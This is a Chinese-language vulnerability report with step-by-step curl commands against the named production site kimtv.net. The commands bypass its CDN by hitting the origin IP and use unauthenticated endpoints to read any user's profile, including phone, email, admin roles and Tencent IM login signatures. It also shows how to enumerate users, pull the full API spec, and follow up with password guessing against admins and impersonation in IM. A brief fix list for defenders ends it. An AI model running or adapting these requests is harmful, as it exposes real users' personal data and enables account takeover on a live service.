# KimTV 生产域 Java 后端未授权读取任意用户档案 + 腾讯 IM UserSig

## 结论
kimtv.net 生产域名背后的 Java 后端（Spring Boot，源站 14.225.253.233，nginx/1.18.0 Ubuntu 按 Host 分 vhost）
把 `/java/user/info` 与 `/java/user/user-info` 两条路由放进了鉴权白名单：不带任何 `token` / Cookie 即返回任意
整数 `userId` 的完整档案，其中包含腾讯云 IM 的 `usersig`（IM 登录凭据）。userId 连续可枚举，`uid=1/2` 为
`role=admin`，`uid=1000` 为 `fictitious=false` 的真实注册用户，不存在的 uid 返回明文
`User not found / Người dùng không tồn tại` —— 构成全站用户存在性 oracle + PII 批量枚举面。

## 前置条件
1. **必须绕过边缘（ESA）**。生产域经阿里云 ESA，同路径边缘直接 `521 Origin Down`
   （`error=connection_refused`、0 字节），打域名拿不到后端。
2. **源站 IP 来自公开 DNS**：`api-dev.kimtv.net` 的 A 记录 = `14.225.253.233`（PTR `vdc-hn01.vnn.vn`），
   也可用 crt.sh 拉 `%.kimtv.net` 证书 SAN 找同族主机再逐个解析。
3. 本机有系统代理时必须 `curl --noproxy '*'`，否则 `--resolve` 被忽略、请求走代理落回 CDN，判定失真。
4. 零账号、零 token、零 Cookie。

## 复现步骤

```bash
IP=14.225.253.233
H=kimtv.net
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36'

# ① 边缘基线（应当失败，证明必须换入口）
curl -sk --noproxy '*' -A "$UA" "https://$H/java/user/info?userId=1" -o /dev/null -w 'HTTP %{http_code} size=%{size_download}\n'
# 期望：521 / 0B / Server: ESA / proxy-status: esa; error=connection_refused; detail=os_error

# ② 源站直连 + Host（命中）
curl -sk --noproxy '*' -A "$UA" --resolve $H:443:$IP \
  "https://$H/java/user/info?userId=1" -o u1.json -w 'HTTP %{http_code} size=%{size_download}\n'
# 期望：200 / ~1095B / server: nginx/1.18.0 (Ubuntu)
#       result 44 字段，role=admin、fictitious=true、email/mobile/name/imId 有值、usersig len=192 前缀 eJyrVgrx

# ③ 第二通道（证明白名单级缺口，不是单路由笔误）
curl -sk --noproxy '*' --resolve $H:443:$IP "https://$H/java/user/user-info?userId=1"
# 期望：200 / ~1088B / 同 44 字段结构

# ④ 真实注册用户（非虚构种子）
curl -sk --noproxy '*' --resolve $H:443:$IP "https://$H/java/user/info?userId=1000"
# 期望：200 / ~838B / role=user、fictitious=false、name+imId 有值、usersig 空

# ⑤ 存在性 oracle
curl -sk --noproxy '*' --resolve $H:443:$IP "https://$H/java/user/info?userId=99999999"
# 期望：200 / 136B / {"errorMsg":"User not found / Người dùng không tồn tại","result":null}

# ⑥ 阴性对照（未注册路由兜底，排除"什么都返回同一内容"）
curl -sk --noproxy '*' --resolve $H:443:$IP "https://$H/java/zzq9x7rand4821?userId=1"
# 期望：200 / 121B / {"errorCode":500,"errorMsg":"Server error, please try again later","message":null,"result":null,"status":"fail"}

# ⑦ 零凭据读契约，直接抄字段名与必填项
curl -sk --noproxy '*' --resolve $H:443:$IP "https://$H/java/v3/api-docs" -o spec.json \
  -w 'HTTP %{http_code} size=%{size_download}\n'
# 期望：200 / 312565B / openapi 3.1.0 / info.title="KimTV WebAPI" / paths=332 / security=[{"token":[]}] / servers.url=http://kimtv.net
python3 -c "import json;d=json.load(open('spec.json'));print('paths=',len(d['paths']));print('\n'.join(sorted(d['paths'])))" > routes.txt
grep -Ei 'user|admin|login|password|reset' routes.txt
```

## 判据表
| 请求（Host: kimtv.net，无 Authorization/Cookie） | 期望 | 意义 |
|---|---|---|
| 经 ESA 打 /java/user/info?userId=1 | 521 / 0B / `error=connection_refused` | 边缘基线，必须换入口 |
| 源站直连 /java/user/info?userId=1 | 200 / 1095B / 44 字段 + usersig | 主判据：零凭证 PII + IM 凭据 |
| 源站直连 /java/user/user-info?userId=1 | 200 / 1088B / 同结构 | 第二通道，白名单级缺口 |
| 源站直连 /java/user/info?userId=1000 | 200 / 838B / role=user、fictitious=false | 覆盖真实会员 |
| 源站直连 /java/user/info?userId=99999999 | 200 / 136B / `User not found` | 存在性 oracle |
| 源站直连 /java/zzq9x7rand4821?userId=1 | 200 / 121B / 通用 errorCode=500 | 阴性对照，排除 catch-all |
| 源站直连 /java/v3/api-docs | 200 / 312565B / 332 paths | 零凭证拿全量契约 |

## 失败时的常见原因
- **没加 `--noproxy '*'`**：`--resolve` 失效，请求落回 ESA 得到 521，误判为不存在。
- **只打域名不打源站 IP**：边缘 521 Origin Down，与后端死活无关。
- **SNI 与 Host 不配**：直接 `https://14.225.253.233/...` 不带 `--resolve`/Host 会命中默认 vhost 或 TLS 名不匹配。
- **用错的源站**：`api-dev.kimtv.net` 同 IP 但属开发库（同 uid=1 的差异键：hasFollow/followerCount/imId/role/registrationDays 不同），生产数据必须用 `Host: kimtv.net`。
- **把 121B 兜底当命中**：状态码一律 200，判据看 body 体积与 JSON 结构。

## 影响与后续利用面
- `uid` 连续整数 → 全量会员 PII（姓名/手机/邮箱/imId/角色）批量枚举；`role=admin` 的 admin uid 可用于定向猜口令/撞库。
- `usersig` 是腾讯云 IM 的登录签名：可直接以受害者身份登录 IM（聊天/客服/私信面），无需密码。
- 契约（332 paths）零凭证可读，后续找登录/改密/充值/提现/上传接口的入参与校验面。

## 处置建议（给防守方）
- 把 `/java/user/info`、`/java/user/user-info` 纳入 token 校验，并做「本人 or 管理员」的归属校验（这两个接口本质是按 id 取对象，属 IDOR）。
- `usersig` 不应随档案下发；单独接口 + 强鉴权 + 短 TTL。
- `/java/v3/api-docs` 在生产关闭或加认证。
- 源站 IP 不应能从公开 DNS（dev 子域）反推，dev 与 prod 源站应分离网段。